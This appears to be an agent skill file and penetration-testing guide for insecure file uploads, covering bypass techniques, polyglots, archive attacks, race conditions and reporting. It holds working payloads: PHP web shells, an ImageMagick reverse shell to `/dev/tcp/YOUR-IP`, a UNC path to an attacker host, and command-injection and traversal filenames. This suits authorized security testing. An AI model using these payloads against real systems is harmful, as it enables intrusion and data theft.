---
name: file_upload
description: Insecure file upload detection, exploitation, and validation — extension/content-type/magic-byte bypass, polyglots, archive attacks, race conditions, and server-specific RCE chains
---

# Insecure File Upload

File upload vulnerabilities occur when an application lets users upload files without properly
validating type, content, storage location, or handling. Impact ranges from simple defacement to
full remote code execution, and the same upload feature commonly serves as the entry point for
several *other* vulnerability classes (XSS, XXE, SSRF, SQLi, command injection) via the filename
or file content rather than the upload mechanism itself.

Core weaknesses behind this class: insufficient file-type validation, improper extension
handling, inadequate content analysis (trusting extension/`Content-Type` over actual bytes),
unsafe storage (executable directories, predictable paths), mishandled file operations
(race conditions during validate-then-move), directory traversal in filenames, and insecure
archive extraction (Zip Slip, symlink abuse).

## Attack Surface

- **Profile/avatar uploads** — extremely common, usually the easiest entry point
- **Document/attachment uploads** — file-sharing and document-management features
- **Media uploads** — image, video, audio; anything with server-side processing (resize,
  transcode, thumbnail generation) is higher-value because processing libraries have their own
  vulnerability history (ImageMagick, Ghostscript, HEIC/AVIF converters, FFmpeg)
- **Import/export & bulk data features** — CSV, XML, XLSX imports
- **CMS admin surfaces** — plugin/theme/template installers, media libraries (WordPress plugin
  ZIPs, Drupal modules, Joomla templates)
- **Backup/restore features**
- **Upload-from-URL features** — "import from URL," "fetch from link" — the server does the
  fetching, which is also an `ssrf` surface in its own right
- **Cloud/object-storage direct uploads** — presigned URL flows (S3-style, or framework patterns
  like Rails Active Storage direct uploads) where the app issues a signed upload URL and the
  client uploads directly to storage, bypassing the app server entirely for that request

Before testing, map: which upload endpoints exist, what client-side checks run (JS-only is
trivially bypassed), what the UI claims is allowed, and what error messages reveal about
server-side checks.

## Detection Techniques

**1. Baseline.** Upload a legitimate expected file type first and confirm normal behavior.

**2. Fingerprint what's actually being checked** — do this in stages, since each stage tells you
which bypass family is worth pursuing:
- Upload a plain `.php` file. "Not an image" (or similar) response ⇒ the server checks *content*,
  not just the extension.
- Upload a file named `.jpg` whose content is pure PHP (no real image data). Rejected ⇒ the
  server checks magic bytes and/or image dimensions, not just the extension string.
- Upload a real image but set `Content-Type: application/x-php` via an intercepting proxy (keep
  the actual bytes/extension as a real image). Rejected ⇒ the server also validates the
  `Content-Type` request header, not just the file itself.

**3. Narrow down the content check depth**, once you know content is inspected:
- Send only the first 3 bytes of a valid magic-number signature (e.g. `FF D8 FF` for JPEG)
  followed directly by PHP code. Accepted ⇒ only magic bytes are checked, nothing deeper.
- Upload a real, small image renamed to `.php`. Rejected ⇒ actual image dimensions are validated
  server-side (not just a magic-byte sniff).
- Upload a real, completely unmodified image. Accepted ⇒ confirms metadata-injection-based
  polyglots (EXIF, chunk-based) are the path forward, since the image itself passes cleanly.

**4. Identify the backend stack.** Bypass technique effectiveness is highly server/language
specific (Apache vs. IIS vs. Jetty vs. Tomcat, PHP vs. ASP.NET vs. Java) — fingerprint this via
headers, error pages, and default paths before picking a bypass family.

**5. Have test infrastructure ready before you start**: an intercepting proxy, a small collection
of test files in different formats, ExifTool, and a web shell payload set.

## Exploitation & Validation

### Basic direct bypass

Most upload forms are only protected by the weakest layer. Start with the simplest thing that
could work:
```
POST /my-account/avatar HTTP/2
Host: target.com
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: image/jpeg

<?php echo file_get_contents('/home/carlos/secret'); ?>
```
Swap the real image bytes for a PHP payload, keep `Content-Type` looking legitimate, and see if
the extension alone is enough to get it rejected — if not, request the uploaded path back and
confirm execution.

### Content-Type / extension bypass family

- **Content-Type header bypass**: if the check is purely on the declared `Content-Type`, keep the
  malicious extension and just set `Content-Type: image/jpeg` (or `png`/`gif`) via your proxy.
- **Alternate/legacy extensions**: when the exact string `.php` is blocklisted, try
  `.php3/.php4/.php5/.php6/.php7`, `.phtml`, `.pht`, `.phps`, `.phpt`, `.phar`, `.pgif`, `.inc`;
  ASP: `.asp`, `.aspx`, `.ashx`, `.asmx`, `.cer`, `.asa`; JSP: `.jsp`, `.jspx`, `.jsw`, `.jsv`,
  `.jspf`; ColdFusion: `.cfm`, `.cfml`, `.cfc`, `.dbm`; also generic script runners `.pl`, `.py`,
  `.rb`, `.cgi`. Full list in `wordlists/dangerous_extensions.txt`.
- **Case manipulation**: `.pHp`, `.PhP5`, `.PhAr` — some blocklists are case-sensitive.
- **Double extensions**: `shell.php.jpg`, `shell.jpg.php`, `shell.php.blah123jpg` (weak regex that
  only checks for `.php` *somewhere* in the name, or only checks the *first*/*last* segment).
- **Trailing characters/delimiters**: trailing dot (`shell.php.` — stripped by Windows, which can
  restore the real extension), trailing space (`shell.php%20`), tab/newline/CR
  (`shell.php%09`/`%0a`/`%0d`), extra slashes (`shell.php/`, `shell.php.\`).
- **Null byte / semicolon truncation** (legacy stacks, PHP < 5.3.4 and similar): `shell.php%00.jpg`,
  `shell.php\x00.jpg`, `shell.asp;.jpg`.
- **NTFS Alternate Data Streams** (Windows): `shell.aspx::$DATA`, `shell.php::$DATA.jpg` — the OS
  writes to the ADS but the filesystem entry keeps the "safe" extension in some configurations.
- **Non-recursive extension stripping**: if the app removes `.php` exactly once, name the file so
  that removing the banned substring leaves a valid one behind: `exploit.p.phphp` → stripping
  `.php` from the middle leaves `exploit.php`.
- **Unicode normalization tricks**: multibyte sequences that normalize to `.`/`..` during server-
  side processing, bypassing naive string-based dot filtering.
- **Filename length truncation**: find the server's max filename length (from error responses),
  then pad so the *dangerous* extension survives truncation and the *safe* one gets cut off:
  `"A"*N + ".php" + ".png"` sized so `.png` falls past the cutoff. The classic case is `wget`
  (truncates around 236 chars) when a server fetches an uploaded-via-URL file with `wget`.
- **Double filename parameter**: send `filename` twice in the multipart body
  (`filename="allowed.jpg"; filename="shell.php"`) to exploit inconsistent parsing between the
  validator and the file-saving code.
- **Server config override files**: if the app lets you upload arbitrary filenames into a
  web-served directory, upload the *server's own config format* to reclassify what executes:
  - **Apache `.htaccess`**: upload one containing `AddType application/x-httpd-php .l33t` (or
    similar) — this makes the server execute a chosen extension as PHP for everything in that
    directory afterward, so a follow-up `shell.<ext>` upload executes even if `.php` itself stays
    blocked.
  - **IIS `web.config`**: upload one with a `<handlers>`/`<mimeMap>` override that maps an allowed
    extension to an executable ISAPI handler (concrete payload in
    `payloads/known_cves_and_server_chains.md`).

### Magic-byte forging & polyglots

- **Magic-byte forging**: prepend the magic bytes of an allowed type before the payload —
  `GIF89a;<?php system($_GET['cmd']); ?>` passes a signature-only check.
- **EXIF metadata polyglot** (survives when the app validates the image *is* real, since the
  image data itself is untouched): inject the payload into an EXIF field of a genuine image with
  ExifTool, then rename to an executable extension:
  ```bash
  exiftool -Comment="<?php echo file_get_contents('/etc/passwd'); ?>" image.jpg -o polyglot.php
  exiftool polyglot.php   # verify the Comment field carries your payload
  ```
  Try other EXIF fields too (`Artist`, `Copyright`, `Description`, `Title`) if `Comment` gets
  stripped. Full walkthrough in `payloads/polyglot_recipes.md`.
- **GIF comment injection**: `GIF89a/*<svg/onload=alert(1)>*/=alert(document.domain)//;` — same
  idea for GIF comment fields, useful for the XSS path rather than RCE.
- **Chunk-based injection for recompressed images** (when the server *reprocesses* the image —
  resize/recompress — which strips EXIF/comment payloads): PNG IDAT-chunk, PLTE-chunk, or
  tEXt-chunk techniques survive recompression better because they interact with the actual pixel
  pipeline rather than metadata. See `payloads/polyglot_recipes.md`.
- **Format-specific structured-content bypass** (e.g. an endpoint expecting a PDF or similar):
  fingerprint the validation library first (does it check just a header string, or real
  structure?), then build the minimal payload that satisfies exactly that check — see
  `payloads/polyglot_recipes.md` for a worked JSON-as-PDF example.

### Path & filename abuse (the filename itself is the injection point)

The filename often flows unsanitized into a path, a shell command, or a SQL query — test all
three independent of whether the *upload* itself is otherwise well-protected:
- **Path traversal**: `filename=../../../../etc/passwd`, `filename=/etc/passwd`
- **UNC path** (Windows): `filename=\\attacker-site.com\file.png` — can trigger an outbound SMB
  connection, useful for hash capture even without full RCE
- **Command injection**: `filename=a$(whoami)z.png`, `` filename=a`whoami`z.png ``,
  `filename="; sleep 10;.jpg"`
- **SQL injection**: `` filename="a';select+sleep(10);--z.png" ``,
  `filename="' OR SLEEP(10)-- -.jpg"`
- **SSRF**: `filename=https://internal.service/data` if the filename is ever used to *fetch*
  rather than just *store*
- **XSS via filename** (if the filename is reflected unescaped in a listing/response):
  `filename="<svg onload=alert(1)>.jpg"`
- **DoS**: extremely long filenames (255+ chars)

### Archive-based attacks (ZIP/TAR)

- **Zip Slip**: craft an archive entry with a traversal path (`../../tmp/shell.php`) so extraction
  writes outside the intended directory.
- **Symlink abuse**: include a symlink pointing at a sensitive file; if the extractor follows it
  on read, or the app later writes through it, that's a read or write primitive:
  ```bash
  ln -s ../../../etc/passwd symindex.txt
  zip --symlinks test.zip symindex.txt
  ```
- **Automated ZIP traversal**: the `evilarc` tool builds traversal-laden archives for you:
  `python2 evilarc.py -o unix -d 5 -p /var/www/html/ shell.php`
- **Tar permission abuse**: a tar with a restrictive parent directory (`chmod 300`) but a
  permissive subdirectory (`chmod 700`) containing symlinks can smuggle access past a
  permissions-based extraction check.
- **ZIP NUL-byte filename smuggling**: name a file `shell.php..pdf`, zip it, then hex-edit the
  byte immediately after `.php` in *both* the local file header and the central directory to
  `0x00` — the validator reads the truncated `.pdf`-looking name, the extractor writes the real
  `shell.php`.
- **Stacked ZIPs**: concatenate two valid ZIPs (`cat benign.zip evil.zip > combined.zip`) — if the
  validator and the extractor disagree about which ZIP's central directory is authoritative, the
  malicious one can slip through validation while the extractor still unpacks it.
- **LFI via the `zip://` wrapper**: once any file lands in an accessible ZIP, some LFI-vulnerable
  endpoints can execute an entry directly:
  `page=zip://path/to/uploaded/file.zip%23shell.php`

Full detail and more variants in `payloads/archive_attacks.md`.

### Race conditions

- **Classic upload race**: if the server saves the file *then* validates/deletes it (rather than
  validating before saving), the file is briefly live and executable. Upload the payload, then
  immediately hammer the predicted path with parallel requests (Burp Intruder / Turbo Intruder)
  to catch the window before deletion.
- **URL-based upload race**: if the app fetches a file from a URL you supply, the temporary local
  copy has a name you may be able to guess (weak generators like PHP's `uniqid()`) or brute-force
  in parallel while it downloads — padding the source file larger widens the race window.
- **HTTP/2 multiplexed upload smuggling**: interleaving unvalidated chunks across concurrent
  streams can bypass per-request validation/size limits in some implementations.
- Always corroborate a suspected race with multiple successful hits, not a single lucky request —
  timing-dependent findings need reproducibility before you trust them.

### Direct `PUT` upload

Check whether the server accepts `PUT` on a static-file path at all:
```
OPTIONS /images/ HTTP/1.1
```
Look for `Allow: GET, POST, PUT` in the response. If `PUT` is allowed, you may be able to write a
file directly to an executable path with no multipart/validation logic involved at all:
```
PUT /images/exploit.php HTTP/1.1
Content-Type: application/x-httpd-php

<?php echo file_get_contents('/etc/passwd'); ?>
```

### Cloud / presigned-upload flows

- **Account-status bypass**: request a presigned/direct-upload URL (e.g. a Rails Active Storage
  `POST /rails/active_storage/direct_uploads`-style endpoint) using a suspended or closed
  account's session — check whether the server still issues a valid signed upload URL regardless
  of account status.
- **Declared-vs-actual mismatch**: use the returned presigned URL to upload a file whose size or
  type differs from what was declared in the original request — tests whether quota/type
  enforcement actually happens server-side or only at request-issuance time.
- Broader object-storage checklist (presigned URL TTL/reuse, IAM scoping, key-confusion, SSRF via
  remote-URL image pipelines, etc.) in `payloads/known_cves_and_server_chains.md`.

### Third-party processing library exploitation

- **ImageMagick / ImageTragick-class bugs**: if the server processes uploaded images with
  ImageMagick, a crafted `.mvg`-style payload embedded in an image-extension file can trigger
  SSRF/LFI/RCE through ImageMagick's own delegate/coder handling:
  ```
  push graphic-context
  viewbox 0 0 640 480
  fill 'url(https://127.0.0.1/test.jpg"|bash -i >& /dev/tcp/YOUR-IP/PORT 0>&1|touch "hello)'
  pop graphic-context
  ```
- **Known-CVE conversion pipelines**: Ghostscript EPS-in-JPG polyglot RCE, php-heic-to-jpg
  filename-sanitization bypass, and other converter-specific CVEs — check the target's
  image/document pipeline dependencies and versions if source/SCA data is available. Full list in
  `payloads/known_cves_and_server_chains.md`.
- **Product/CMS-specific upload CVEs**: UniSharp Laravel Filemanager, Gibbon LMS, SOPlanning, and
  similar — same file, worked examples with exact request shapes.

### Server-specific auto-execution paths

Some application servers execute *anything* dropped into certain directories, independent of the
upload endpoint's own validation — if you can write a file there by any means (including a
chained path-traversal-in-filename bug), it runs automatically:
- **Jetty**: dropping a WAR/XML into `$JETTY_BASE/webapps/` auto-deploys it, no further config
  needed.
- **Tomcat via GZIP + path traversal**: if the upload handler accepts `Content-Encoding: gzip` and
  a query parameter controls the save path, traverse into `webapps/ROOT/` and gzip-compress a JSP
  payload as the body.
- **Axis2 SOAP `uploadFile`**: default credentials (`admin`/`trubiquity` historically) plus a
  traversal in the `jobDirectory` field can drop a JSP into the webapps tree; combine with SSRF if
  the SOAP port isn't externally reachable.
- **uWSGI `.ini` upload/edit**: an `.ini` with `exec://`-style directives executes on reload/
  auto-reload — can sometimes be smuggled inside an otherwise-valid image/PDF to pass content
  validation on the way in.
- **Windows NTFS junctions** (local-access scenarios only): if you know your own per-user upload
  folder name, delete it and replace it with a junction (`mklink /J`) pointing at the webroot, so
  subsequent uploads land directly in served, executable space.

Concrete request shapes for all of the above in `payloads/known_cves_and_server_chains.md`.

### Upload endpoint WAF/validation-fingerprinting tricks

- **Parameter pollution on the endpoint itself**: `/?file=xx.php` blocked but `/?file===xx.php`
  passed, in some WAF configurations.
- **EICAR string**: upload the standard EICAR test string to check whether *any* antivirus/scanner
  sits in front of the pipeline before investing time in AV-evasion-specific bypasses.

### What an accepted extension actually buys you (extension → impact)

Testing an upload isn't finished at "it accepted the file" — map the accepted extension to its
real exploitation path:
- **Web shells / RCE**: `.php*`, `.asp*`, `.jsp*`, ColdFusion, `.pl/.py/.rb/.cgi`, `.htaccess`
  (if Apache allows override), `.config` (`web.config` for IIS)
- **Client-side (stored XSS / open redirect / phishing)**: `.svg`, `.gif` (via comments),
  `.html`/`.js`, `.wasm`
- **Protocol/parser abuse**: `.svg` (also SSRF/XXE), `.xml` (XXE), `.xlsx`/`.pptx` (zip-of-XML —
  XXE/blind XXE), `.avi`/`.mov` (LFI/SSRF via external streams/subtitles), `.zip`
  (LFI via `zip://`, Zip Slip, zip-bomb DoS)
- **Other**: `.csv` (formula/CSV injection), `.png`/`.jpeg` (pixel-flood DoS via crafted
  dimensions), `.scf` (Windows shortcut — forces an NTLM hash disclosure over UNC when browsed)

Concrete payloads for the SVG-based ones (by far the highest-yield client-side path) in
`payloads/svg_xss_ssrf_payloads.md`.

### Post-upload checks worth doing regardless of RCE

- **IDOR on uploaded files**: swap the file/attachment identifier between two authorized test
  accounts — the same discipline as the `idor` class, applied specifically to upload/download
  endpoints, which are frequently checked less carefully than the main CRUD API for a resource.
- **EXIF data retention**: upload a real photo that has EXIF data (device, GPS, timestamps —
  test images with known EXIF are readily available for this), fetch the served copy, and check
  with an EXIF viewer whether the metadata is still present. Unstripped EXIF (especially GPS) on
  a public-facing upload is a legitimate, if lower-severity, information-disclosure finding on
  programs that accept it.

## False Positives

- Client-side-only extension/type checks that a server-side check independently re-validates —
  confirm the bypass survives with JavaScript fully disabled and the request replayed from a
  proxy, not just "the browser let me pick the file."
- An accepted "dangerous" extension that is never actually served/executable (e.g. stored outside
  the webroot, served with a forced `Content-Disposition: attachment`, or on a separate
  non-executing static/CDN domain) — confirm the file is both reachable *and* executes/renders
  before calling it a finding.
- A magic-byte/polyglot upload that's accepted but then silently re-encoded/recompressed by the
  server (thumbnail generation, image optimization) — verify by actually fetching the stored copy
  and confirming your payload survived the processing pipeline, not just that the initial upload
  returned 200.
- EXIF/metadata still present in a *test* upload you made — confirm this isn't stripped
  asynchronously (some pipelines process on a delay) before reporting.

## Impact

- Remote code execution via web shell upload (the ceiling for this class)
- Stored XSS (SVG/GIF/HTML/JS uploads rendered to other users)
- SSRF and XXE (SVG, XML, XLSX/PPTX, PDF uploads with external entity/reference support)
- Local file inclusion / arbitrary file read (via `zip://` wrapper chaining, or via
  Content-Type-confusion endpoints that accept a file *descriptor* rather than file *bytes*)
- Denial of service (zip bombs, pixel-flood images, XML entity expansion)
- Information disclosure (retained EXIF/metadata, path/config leaks via error messages)
- Command/SQL injection via unsanitized filenames flowing into shell commands or queries
- Account/storage abuse via presigned-upload-flow logic flaws (quota evasion, uploading as a
  suspended account)

## Reporting Notes

Severity should track how far you actually got: a magic-byte bypass that lands a shell and gets
you `whoami` output is Critical; an SVG upload that only demonstrates a `alert()` popup in your
own test session is a much lower-severity stored-XSS finding until you show it fires for another
user's session. State the exact bypass chain used (extension trick + content trick + any server
config quirk exploited), the exact stored path, and whether execution was confirmed by requesting
the file back (not just inferred from a 200 on upload).

## References

- Your own testing notes — PortSwigger Web Security Academy-style avatar-upload walkthroughs plus
  a hacktricks-style checklist of product-specific CVEs and server-execution chains (extension
  blacklist/whitelist bypass staging, polyglot construction via ExifTool, race-condition and
  server-specific RCE checklists). Kept out of this project's tracked files per your instruction —
  cite this file's origin yourself if you want a durable pointer back to it.
- SnailSploit/offensive-checklist — `file-upload.md`
  (`https://github.com/SnailSploit/offensive-checklist/blob/main/file-upload.md`): source for the
  cloud/object-storage checklist, chunked/streaming upload race notes, extension→impact matrix,
  and several of the CVE entries merged above. Also kept out of this project's tracked files per
  your instruction.
- Fuxploider (`https://github.com/almandin/fuxploider`) — automated file-upload vulnerability
  scanner
- Burp Upload Scanner extension (PortSwigger BApp Store)

---

Supporting files for this vulnerability class live alongside this README:

- `wordlists/dangerous_extensions.txt` — extensions worth fuzzing across every server stack
- `payloads/extension_bypass.txt` — trailing-character/double-extension/case-manipulation strings
- `payloads/svg_xss_ssrf_payloads.md` — concrete SVG/GIF payloads (XSS, SSRF, XXE, open redirect)
- `payloads/polyglot_recipes.md` — ExifTool EXIF polyglot walkthrough, magic-byte forging, PNG
  chunk techniques, JSON-as-PDF bypass
- `payloads/archive_attacks.md` — Zip Slip, symlink abuse, stacked-ZIP, NUL-byte filename smuggling
- `payloads/known_cves_and_server_chains.md` — product CVEs, Jetty/uWSGI/Tomcat/Axis2 chains,
  IIS `web.config` payload, cloud/object-storage checklist

`file-upload-agent` reads this file first, then checks these directories and uses whatever it
finds directly via `Bash`.
